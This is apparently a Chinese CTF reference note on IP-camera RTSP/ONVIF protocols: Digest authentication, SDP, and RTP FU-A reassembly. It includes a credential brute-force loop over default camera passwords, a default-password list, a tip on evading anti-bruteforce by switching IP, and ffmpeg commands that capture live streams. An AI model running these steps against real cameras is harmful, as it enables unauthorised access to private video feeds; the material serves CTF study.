---
title: CTF Misc - RTSP/ONVIF 摄像头：Digest 认证、SDP 与 FU-A 分片
categories: ["misc"]
topics:
  - RTSP 方法与 CSeq 语义
  - Digest 认证报文与 response 计算
  - SDP 媒体描述与 SETUP/PLAY 链路
  - RTP 头与 H.264 FU-A 分片
  - ONVIF SOAP 接口与默认口令
  - 未授权访问判据与 ffmpeg 抓流
signals:
  - rtsp
  - onvif
  - digest
  - sdp
  - rtp
  - fu-a
  - camera
load_when: 题目给出 554/8554 端口、rtsp:// 地址、ONVIF SOAP 服务或摄像头固件镜像，需要手工构造 RTSP 请求、验凭据或拆 RTP 分片时加载本篇。
---

# CTF Misc - RTSP/ONVIF 摄像头：Digest 认证、SDP 与 FU-A 分片

> **适用版本** RTSP 1.0（RFC 2326）、ONVIF Core 2.4+、H.264 RTP 载荷（RFC 6184）；Python 3.12（本机 3.12.6 实测）
> **最后更新** 2026-12-04
> **覆盖** RTSP 报文结构、Digest 挑战应答、SDP 字段、RTP/FU-A 解包、ONVIF 接口与弱口令判据
> **参考** 见文末「参考来源」，全部为 RFC、ONVIF 官方规范与开源项目地址

**目录**

1. [识别与 Triage](#识别与-triage)
2. [核心知识点](#核心知识点)
3. [攻击链与解题流程](#攻击链与解题流程)
4. [常见变体与绕过](#常见变体与绕过)
5. [工具与脚本模板](#工具与脚本模板)
6. [易错点与验证](#易错点与验证)
7. [进阶方向](#进阶方向)
8. [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：题面出现 `rtsp://ip:554/Streaming/Channels/101`、`/onvif/device_service`、`.mp4` 附件里时间戳不连续，或镜像里出现 `Hipcam RealServer`、`H264DVR`、`IPCAM` 字样。

5 分钟检查命令（bash）：

```bash
curl -s -i -X OPTIONS rtsp://192.168.1.64:554/ | head -12        # 免认证即 200 + Public 方法表
nmap -Pn -p554,8554,80,8000,8899 --script rtsp-methods 192.168.1.64
curl -s -i 'http://192.168.1.64/onvif/device_service' -H 'Content-Type: application/soap+xml' -d @getinfo.xml | head -20
```

| 现象 | 推断 | 下一步 |
| --- | --- | --- |
| OPTIONS 返回 200 且 `Public: OPTIONS, DESCRIBE, SETUP, PLAY, TEARDOWN` | 未授权可探测，仅播放需认证 | 直接 DESCRIBE，看 401 的 realm |
| OPTIONS 直接 401 | 全局认证，无免认证面 | 走 §Step 3 的 Digest 弱口令 |
| `Server: Hipcam RealServer/V1.0` | 固件老，默认口令命中率高 | 试 `admin:admin`、`admin:12345` |
| 80 端口返回 ONVIF WSDL | 存在 SOAP 面 | 先 `GetSystemDateAndTime`（常免认证） |
| 附件是 RTP dump（首字节 0x80） | 需要手工重组 H.264 | 按 §核心 4 拆 FU-A |

## 核心知识点

### 1. RTSP 报文：请求行 + 头部 + 空行

请求行格式 `METHOD uri RTSP/1.0\r\n`，头部 `Key: Value\r\n`，以**空行**结束（`\r\n\r\n`）。核心头部：

| 头部 | 出现位置 | 说明 |
| --- | --- | --- |
| `CSeq` | 所有请求与响应 | 递增整数，响应必须原样回显 |
| `Public` | OPTIONS 响应 | 服务器支持的方法表 |
| `Content-Type` / `Content-Length` | 带体消息 | SDP 体长度必须准确 |
| `Transport` | SETUP 请求/响应 | `RTP/AVP;unicast;client_port=5000-5001` |
| `Session` | SETUP 之后的请求 | 形如 `Session: 12345678;timeout=60` |
| `Authorization` | 认证后请求 | Basic 或 Digest |

方法语义：`OPTIONS` 探测能力、`DESCRIBE` 取 SDP、`SETUP` 建传输通道、`PLAY` 开播、`TEARDOWN` 结束；`GET_PARAMETER` 常被用作保活。状态码重点是 `200`、`401`、`404`（URL 不存在）、`454`（Session 失效）、`461`（Transport 不支持）。

### 2. Digest 认证：三段 MD5

401 挑战：`WWW-Authenticate: Digest realm="IP Camera", nonce="c0ffee1234deadbeef", qop="auth"`。客户端计算：

- `ha1 = MD5(username:realm:password)`
- `ha2 = MD5(method:uri)`，uri 必须与请求行**逐字符一致**（含 query）
- `response = MD5(ha1:nonce:nc:cnonce:qop:ha2)`；无 `qop` 时退化为 `MD5(ha1:nonce:ha2)`

本机实测（user=admin、pwd=admin123、realm=IP Camera、nonce=c0ffee1234deadbeef、nc=00000001、cnonce=0a4f113b）：`ha1=e09f5de7487836af7ca7a649288921f5`、`ha2=b5032047f3acc3227e88a91732cc21a9`、`response=cd9f6a5d4be2addd69b69ccc9590252c`。多数老固件同时接受 `Authorization: Basic YWRtaW46YWRtaW4=`，爆破时先试 Basic 再算 Digest。

### 3. SDP 与播放链路

DESCRIBE 的 200 响应体是 SDP：

```text
v=0
o=- 1600000000 1 IN IP4 192.168.1.64
t=0 0
a=control:*
m=video 0 RTP/AVP 96
a=rtpmap:96 H264/90000
a=fmtp:96 packetization-mode=1;profile-level-id=64001f
a=control:track1
```

`m=` 行的 `96` 是动态载荷类型（与 RTP 头里的 PT 对应）；`a=rtpmap:96 H264/90000` 给出时钟频率 90000（用于把 RTP 时间戳差换算成秒）；`a=control:track1` 是 SETUP 的相对 URL，拼在 `Content-Base` 之后。链路：`OPTIONS` → `DESCRIBE` 拿 `Content-Base` 与 SDP → `SETUP Content-Base+track1`，`Transport: RTP/AVP;unicast;client_port=5000-5001`，响应里带 `server_port` 与 `ssrc` → `PLAY` 带 `Session` → 数据走 UDP 或 TCP interleaved（`$<channel><len>` 前缀）。

### 4. RTP 头与 H.264 FU-A

RTP 固定头 12 字节：

| 偏移 | 长度 | 字段 | 本例取值 |
| --- | --- | --- | --- |
| 0 | 1 | V/P/X/CC | 0x80 → V=2, CC=0 |
| 1 | 1 | M/PT | 0x60 → M=0, PT=96 |
| 2 | 2 | sequence | 0x1234 |
| 4 | 4 | timestamp | 90000 Hz 时钟 |
| 8 | 4 | SSRC | 0xdeadbeef |
| 12 | n | 载荷 | NAL 或 FU-A |

NAL 类型在载荷首字节低 5 位：`1–23` 为单包，`24` 为 STAP-A 聚合，`28` 为 FU-A 分片。FU-A 用两个字节：`indicator = F|NRI|28`、`header = S|E|R|type`。本机样本 `indicator=0x7c`（type=28、NRI=3）、`header=0x85`（S=1、E=0、原 type=5 即 IDR 片），重建 NAL 首字节 `(0x7c & 0xe0) | (0x85 & 0x1f) = 0x65`，其后拼接各分片载荷。单分片上限约 `1500-12-8-20 = 1460` 字节。

### 5. ONVIF SOAP：两个必试接口

请求发到 `http://ip/onvif/device_service`，`Content-Type: application/soap+xml`。`GetSystemDateAndTime` 通常**免认证**，先拿设备时间（WS-Security 的 `Created` 与之偏差超过 5 分钟会导致后续调用失败）。`GetDeviceInformation` 需 WS-Security UsernameToken（`PasswordDigest = Base64(SHA1(nonce + created + password))`），返回厂商、型号、固件版本。`GetStreamUri` 返回真实 RTSP 地址：

```xml
<GetStreamUri><StreamSetup><Stream>RTP-Unicast</Stream>
<Transport><Protocol>RTSP</Protocol></Transport></StreamSetup>
<ProfileToken>Profile_1</ProfileToken></GetStreamUri>
```

常见默认口令：`admin:admin`、`admin:12345`、`admin:admin12345`、`admin:888888`、`root:pass`、`admin:(设备验证码)`。海康新版固件激活后无默认口令，改看 CVE 列表与 ISAPI 未授权读取。

### 时效性：当前版本窗口与失效分层

- **分层口径**：L1 协议/规范层（RTSP 1.0、Digest 认证公式、RTP 与 FU-A 载荷格式）｜L2 客户端/库层（ffmpeg、onvif-zeep、curl 的具体版本行为）｜L3 部署/环境层（固件默认口令策略、WS-Security 时间窗、NAT 下的 UDP 丢包）｜L4 题型层（扫真实 IP 还是给 pcap/RTP dump 做离线重组）。L1 自 1998 年几乎冻结，L3 由厂商固件策略决定，一次强制激活就能让默认口令表作废。
- **L1｜RTSP 1.0（RFC 2326）**：仍然成立。1998 年的标准至今是 IPC 固件的唯一实现，RTSP 2.0（RFC 7826，2016）在摄像头侧基本没有落地；所以正文 §1 的请求行、空行结束、`CSeq` 原样回显这几条可以一直用。
- **L1｜Digest 认证（RFC 7616）**：条件可用。规范早已把 MD5 列为不推荐并给出 SHA-256 选项，但 IPC 固件普遍只实现 MD5，正文那三段 `MD5(ha1:nonce:nc:cnonce:qop:ha2)` 仍是通行路径；只有挑战里出现 `algorithm=SHA-256` 时才需要换哈希。
- **L1｜RTP 与 H.264 FU-A（RFC 6184）**：仍然成立。FU-A（type 28）与 STAP-A（24）的 indicator/header 布局未变，重建 NAL 首字节仍是 `(ind & 0xe0) | (fu & 0x1f)`；但 2023 年后新设备 H.265 占比上升，H.265 的分片类型是 49（RFC 7798），脚本必须按 SDP 的 `rtpmap` 分支。
- **L2｜ffmpeg 的版本与选项**：窗口收窄。正文标的 6.1 已到 8.0（2025），`-rtsp_transport tcp` 未变，但 `-stimeout` 早在 2021 年就被 `-timeout` 取代、8.0 里再传会走弃用路径；脚本统一写 `-timeout 5000000`，照抄老 writeup 会直接报错退出。
- **L2｜onvif-zeep 0.2.12**：仅历史题（库路径）。它依赖 zeep 3.x 与旧版 requests，Python 3.12 上装完常在 `pkg_resources` 处报错；要么换 onvif-zeep-async，要么按正文 §5 手写两段 SOAP 更省事——CTF 里需要的往往只是 `GetSystemDateAndTime`。
- **L3｜默认口令**：窗口收窄。海康 2015 年后固件强制首次激活改密，2021 年起新设备出厂无默认口令，大华与宇视同样收紧；`admin:admin`、`admin:12345` 只对 2018 年前的固件或 CTF 自建靶有效，真实设备要改看 ISAPI 未授权与对应 CVE。
- **L3｜ONVIF 的 WS-Security 时间窗**：仍然成立。`PasswordDigest = Base64(SHA1(nonce + created + password))`，`Created` 与设备时间偏差超过 5 分钟常被直接拒绝；容器里时钟漂移是最高频的失败原因，先 `GetSystemDateAndTime` 拿设备时间再签名。
- **L3｜TCP interleaved 通道**：仍然成立。`$` 加 channel 再加 2 字节大端长度的封装没变，`-rtsp_transport tcp` 仍是 NAT 与丢包环境下最稳的取流方式；UDP 下"有包无画面"的老问题依旧，正文 §易错点 表里那一行仍然适用。
- **L4｜题型**：窗口收窄。直接扫真实 IP 的题因合规在减少，2023 年后更多给 pcap 或 RTP dump 做离线重组；正文 §4 的 FU-A 拆包比 §5 的 ONVIF 更常被考，SDP 里 `a=rtpmap` 与 RTP 头 PT 的一致性检查是必做动作。
- **验证**：`curl -s -i -X OPTIONS rtsp://host:554/ | head -5` 的 `Public` 头里应含 DESCRIBE，拿到流后 `ffprobe -v error -show_entries stream=codec_name,width,height` 有输出才算通；离线 pcap 则用 `tshark -r cap.pcap -Y rtp -T fields -e rtp.seq -e rtp.p_type | head` 确认 PT 与 SDP 的 `rtpmap` 对得上。

## 攻击链与解题流程

### Step 1：确认 RTSP 端口与方法表

```bash
curl -s -i -X OPTIONS rtsp://192.168.1.64:554/ | tr -d '\r' | head -12
```

**前提**：题目给了内网地址或端口映射，本机能到 554。
**失败分支**：超时 → 换 8554/554/10554，或 `nmap -p- --open` 找非标端口；返回 `454` → URL 少了 `Content-Base` 前缀，改试 `/Streaming/Channels/101`、`/cam/realmonitor?channel=1&subtype=0`、`/live.sdp`。

### Step 2：DESCRIBE 取 SDP

```bash
curl -s -i -X DESCRIBE -H 'Accept: application/sdp' rtsp://192.168.1.64:554/Streaming/Channels/101 | tr -d '\r' | head -30
```

**前提**：OPTIONS 通过了认证或本来就免认证。
**失败分支**：401 且 `WWW-Authenticate: Basic` → 直接 `curl -u admin:admin`；401 且 Digest → 用 §工具 的脚本算 response，或让 ffmpeg 代算（`ffmpeg -i rtsp://admin:pass@ip/...` 会自动处理 Digest）。

### Step 3：凭据判定（先 Basic 后 Digest）

```bash
for p in admin:admin admin:12345 admin:admin12345 root:pass admin:888888; do
  u=${p%%:*}; pw=${p#*:}
  code=$(curl -s -o /dev/null -w '%{http_code}' -u "$u:$pw" -X DESCRIBE -H 'Accept: application/sdp' \
    rtsp://192.168.1.64:554/Streaming/Channels/101); [ "$code" = 200 ] && echo "HIT $p"
done
```

**前提**：目标允许重复尝试，无账户锁定（摄像头通常无锁）。
**失败分支**：全部 401 → 改用 ONVIF `GetStreamUri` 或 ISAPI 未授权接口；出现 403/503 → 触发了防爆破，放慢并换 IP。

### Step 4：ONVIF 侧面取流

```bash
curl -s 'http://192.168.1.64/onvif/device_service' -H 'Content-Type: application/soap+xml; charset=utf-8' \
  -d '<s:Envelope xmlns:s="http://www.w3.org/2003/05/soap-envelope"><s:Body><GetSystemDateAndTime xmlns="http://www.onvif.org/ver10/device/wsdl"/></s:Body></s:Envelope>'
```

**前提**：80/8000/8899 上有 ONVIF 服务。
**失败分支**：返回 `SOAP-ENV:VersionMismatch` → 换 SOAP 1.1 命名空间与 `text/xml`；返回 401 → 用设备时间生成 WS-Security 头，或回退 Step 3。

### Step 5：抓流验证并留证

```bash
ffmpeg -y -rtsp_transport tcp -timeout 5000000 -i 'rtsp://admin:admin123@192.168.1.64:554/Streaming/Channels/101' -t 5 -c copy /tmp/proof.mp4
ffprobe -v error -show_entries stream=codec_name,width,height -of csv /tmp/proof.mp4
```

**前提**：已拿到可用凭据或未授权可播。
**失败分支**：`method SETUP failed: 461` → 加 `-rtsp_transport tcp`；`Invalid data found` → 码流是 H.265，用 `-c copy` 仍可存但需换播放器；能连上但无帧 → 目标要求 `PLAY` 前的 `Session`，改用 §工具 的手工三步。

## 常见变体与绕过

| 变体 | 特征 | 处理 |
| --- | --- | --- |
| URL 变体 | 海康 `/Streaming/Channels/101`、大华 `/cam/realmonitor?channel=1&subtype=0` | 按厂商前缀逐条试，`404` 与 `454` 含义不同 |
| 仅 Basic | `WWW-Authenticate: Basic realm="..."` | `curl -u` 直接过，无需算 Digest |
| Digest 无 qop | 挑战里没有 `qop="auth"` | 用 `MD5(ha1:nonce:ha2)` 而非带 nc/cnonce 的公式 |
| TCP interleaved | 响应 `Transport: RTP/AVP/TCP;interleaved=0-1` | 载荷以 `$` + channel + 2 字节长度开头 |
| ONVIF 时间漂移 | WS-Security 报 `Created` 过期 | 先 `GetSystemDateAndTime`，用设备时间 |

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 安装命令 |
| --- | --- | --- |
| python3 | 3.12.6（本机实测） | 系统自带，`python3 --version` |
| ffmpeg / ffprobe | 6.1.1（**本机未实测**） | `apt install ffmpeg` 或 `brew install ffmpeg` |
| nmap（rtsp-methods） | 7.94（**本机未实测**） | `apt install nmap` |
| curl（RTSP 支持） | 8.5.0（**本机未实测**） | `apt install curl` |
| onvif-zeep | 0.2.12（**本机未实测**） | `pip install "onvif-zeep==0.2.12"` |
| tshark（RTP 解析） | 4.2.2（**本机未实测**） | `apt install tshark` |

常用命令：

```bash
ffmpeg -y -rtsp_transport tcp -i 'rtsp://admin:admin123@192.168.1.64:554/Streaming/Channels/101' -t 5 -c copy proof.mp4
tshark -r cap.pcap -Y 'rtp' -T fields -e rtp.seq -e rtp.timestamp -e rtp.p_type | head
```

### 最小可复现示例

```python
# demo.py —— 构造 RTSP DESCRIBE 请求、解析自造响应、算 Digest、拆 FU-A 分片
import hashlib
import re

MD5 = lambda s: hashlib.md5(s.encode()).hexdigest()
USER, PWD = "admin", "admin123"
REALM, NONCE = "IP Camera", "c0ffee1234deadbeef"
URI = "rtsp://192.168.1.64:554/Streaming/Channels/101"
CNONCE, NC = "0a4f113b", "00000001"

def digest(user, pwd, method="DESCRIBE", uri=URI):
    ha1 = MD5(f"{user}:{REALM}:{pwd}")
    ha2 = MD5(f"{method}:{uri}")
    return ha1, ha2, MD5(f"{ha1}:{NONCE}:{NC}:{CNONCE}:auth:{ha2}")

ha1, ha2, resp = digest(USER, PWD)
REQ = (
    f"DESCRIBE {URI} RTSP/1.0\r\nCSeq: 2\r\nAccept: application/sdp\r\n"
    f'Authorization: Digest username="{USER}", realm="{REALM}", nonce="{NONCE}", '
    f'uri="{URI}", response="{resp}", qop=auth, nc={NC}, cnonce="{CNONCE}"\r\n\r\n'
)
print("== 请求 ==")
print(REQ.replace("\r\n", "\\r\\n").strip())
print("字节数", len(REQ.encode()), "以 CRLF CRLF 结尾", REQ.endswith("\r\n\r\n"))

SDP = ("v=0\r\no=- 1600000000 1 IN IP4 192.168.1.64\r\ns=Media Server\r\nt=0 0\r\n"
       "a=control:*\r\nm=video 0 RTP/AVP 96\r\na=rtpmap:96 H264/90000\r\n"
       "a=fmtp:96 packetization-mode=1;profile-level-id=64001f\r\na=control:track1\r\n")
CHAL = ("RTSP/1.0 401 Unauthorized\r\nCSeq: 1\r\nServer: Hipcam RealServer/V1.0\r\n"
        f'WWW-Authenticate: Digest realm="{REALM}", nonce="{NONCE}", qop="auth"\r\n\r\n')
OK = ("RTSP/1.0 200 OK\r\nCSeq: 2\r\nContent-Type: application/sdp\r\n"
      f"Content-Length: {len(SDP)}\r\nContent-Base: {URI}/\r\n\r\n" + SDP)

def parse_rtsp(blob):
    head, body = blob.split("\r\n\r\n", 1)
    lines = head.split("\r\n")
    code, text = re.match(r"RTSP/1\.0 (\d{3}) (.+)", lines[0]).groups()
    hdr = {}
    for l in lines[1:]:
        k, v = l.split(":", 1)
        hdr[k.strip().lower()] = v.strip()
    return code, text, hdr, body

c_code, c_txt, c_hdr, _ = parse_rtsp(CHAL)
m = re.search(r'realm="([^"]+)", nonce="([^"]+)", qop="([^"]+)"', c_hdr["www-authenticate"])
print("== 401 挑战 ==")
print("状态", c_code, c_txt, "| CSeq", c_hdr["cseq"], "| Server", c_hdr["server"])
print("challenge realm=%s nonce=%s qop=%s" % m.groups())
r_code, r_txt, r_hdr, body = parse_rtsp(OK)
print("== 200 响应 ==")
print("状态", r_code, r_txt, "| CSeq", r_hdr["cseq"], "| Content-Base", r_hdr["content-base"])
print("Content-Length", r_hdr["content-length"], "实际 SDP 字节", len(body.encode()))
print("SDP m= 行:", [l for l in body.split("\r\n") if l.startswith("m=")])
print("SDP rtpmap 行:", [l for l in body.split("\r\n") if l.startswith("a=rtpmap")])
print("SDP control 行:", [l for l in body.split("\r\n") if l.startswith("a=control")])

print("== Digest ==")
print(f"ha1=MD5({USER}:{REALM}:{PWD})={ha1}")
print(f"ha2=MD5(DESCRIBE:{URI})={ha2}")
print(f"response(qop=auth,nc={NC})={resp}")
print("response(无 qop)=MD5(ha1:nonce:ha2)=", MD5(f"{ha1}:{NONCE}:{ha2}"))

print("== FU-A ==")
raw = bytes([0x80, 0x60, 0x12, 0x34, 0, 0, 0x0A, 0xBC, 0xDE, 0xAD, 0xBE, 0xEF,
             0x7C, 0x85, 0x65, 0x88, 0x84, 0x00, 0x21, 0xFF])
ind, fu = raw[12], raw[13]
print(f"pt={raw[1] & 0x7F} mark={raw[1] >> 7} seq=0x{(raw[2] << 8) | raw[3]:04x} "
      f"ssrc=0x{int.from_bytes(raw[8:12], 'big'):08x}")
print(f"FU indicator=0x{ind:02x} type={ind & 0x1F} nri={(ind >> 5) & 3} "
      f"| FU header=0x{fu:02x} S={fu >> 7} E={(fu >> 6) & 1} orig_type={fu & 0x1F}")
print("分片载荷", len(raw) - 14, "字节；重建 NAL 首字节 =", hex((ind & 0xE0) | (fu & 0x1F)))

# 期望输出:（本机 python3 3.12.6 实跑，逐字复制）
# == 请求 ==
# DESCRIBE rtsp://192.168.1.64:554/Streaming/Channels/101 RTSP/1.0\r\nCSeq: 2\r\nAccept: application/sdp\r\nAuthorization: Digest username="admin", realm="IP Camera", nonce="c0ffee1234deadbeef", uri="rtsp://192.168.1.64:554/Streaming/Channels/101", response="cd9f6a5d4be2addd69b69ccc9590252c", qop=auth, nc=00000001, cnonce="0a4f113b"\r\n\r\n
# 字节数 330 以 CRLF CRLF 结尾 True
# == 401 挑战 ==
# 状态 401 Unauthorized | CSeq 1 | Server Hipcam RealServer/V1.0
# challenge realm=IP Camera nonce=c0ffee1234deadbeef qop=auth
# == 200 响应 ==
# 状态 200 OK | CSeq 2 | Content-Base rtsp://192.168.1.64:554/Streaming/Channels/101/
# Content-Length 199 实际 SDP 字节 199
# SDP m= 行: ['m=video 0 RTP/AVP 96']
# SDP rtpmap 行: ['a=rtpmap:96 H264/90000']
# SDP control 行: ['a=control:*', 'a=control:track1']
# == Digest ==
# ha1=MD5(admin:IP Camera:admin123)=e09f5de7487836af7ca7a649288921f5
# ha2=MD5(DESCRIBE:rtsp://192.168.1.64:554/Streaming/Channels/101)=b5032047f3acc3227e88a91732cc21a9
# response(qop=auth,nc=00000001)=cd9f6a5d4be2addd69b69ccc9590252c
# response(无 qop)=MD5(ha1:nonce:ha2)= ae68b80fb9730021dfd7d6909eb92c56
# == FU-A ==
# pt=96 mark=0 seq=0x1234 ssrc=0xdeadbeef
# FU indicator=0x7c type=28 nri=3 | FU header=0x85 S=1 E=0 orig_type=5
# 分片载荷 6 字节；重建 NAL 首字节 = 0x65
```

响应文本是自造的最小样本，不含真实设备指纹；把 `CHAL`、`OK` 换成抓包得到的原始字节即可复用同一 `parse_rtsp`。

## 易错点与验证

| 现象 | 原因 | 验证方式 |
| --- | --- | --- |
| 401 反复出现，凭据确认正确 | `uri=` 与请求行不一致（漏 query 或末尾斜杠） | 打印两次字符串做 `==` 比较 |
| 200 但 `Content-Length` 与实际不符 | SDP 里混入了 `\n` 而非 `\r\n` | `len(body.encode())` 与头部比对 |
| SETUP 返回 454 | 少了 `Session` 或 Session 过期 | 逐请求带同一 `Session` 值，CSeq 递增 |
| 有 UDP 包但无画面 | 分片丢失或 MTU 不足 | 换 `-rtsp_transport tcp` 对比 |
| H.264 解码报错 | FU-A 重建时丢了 NRI/首字节 | 检查 `ind & 0xe0` 是否并入载荷首字节 |

## 进阶方向

- 完整 RTP 重组：按 `seq` 排序、按 `timestamp` 分组，把 FU-A 首尾标志拼成完整 NAL，再交给 `ffmpeg -f h264`。
- ONVIF 自动化：用 `onvif-zeep` 走 `GetSystemDateAndTime` → WS-Security → `GetStreamUri` 全链路，绕过 RTSP 侧认证。
- 私有协议：海康/大华的加密码流需要设备侧密钥，研究固件里的密钥派生与 ISAPI 未授权读；抓流后保留 `ffprobe` 输出与 Digest 中间值供复现。

## 参考来源

- [RFC 2326: Real Time Streaming Protocol (RTSP)](https://www.rfc-editor.org/rfc/rfc2326) 访问于 2026-12-04
- [RFC 3550: RTP: A Transport Protocol for Real-Time Applications](https://www.rfc-editor.org/rfc/rfc3550) 访问于 2026-12-04
- [RFC 6184: RTP Payload Format for H.264 Video](https://www.rfc-editor.org/rfc/rfc6184) 访问于 2026-12-04
- [RFC 7616: HTTP Digest Access Authentication](https://www.rfc-editor.org/rfc/rfc7616) 访问于 2026-12-04
- [ONVIF Core Specification](https://www.onvif.org/specs/core/ONVIF-Core-Specification.pdf) 访问于 2026-12-04
- [FFmpeg Protocols: rtsp](https://ffmpeg.org/ffmpeg-protocols.html#rtsp) 访问于 2026-12-04
- [Nmap NSE: rtsp-methods](https://nmap.org/nsedoc/scripts/rtsp-methods.html) 访问于 2026-12-04
- [onvif-zeep（Python ONVIF 客户端）](https://github.com/FalkTannhaeuser/python-onvif-zeep) 访问于 2026-12-04
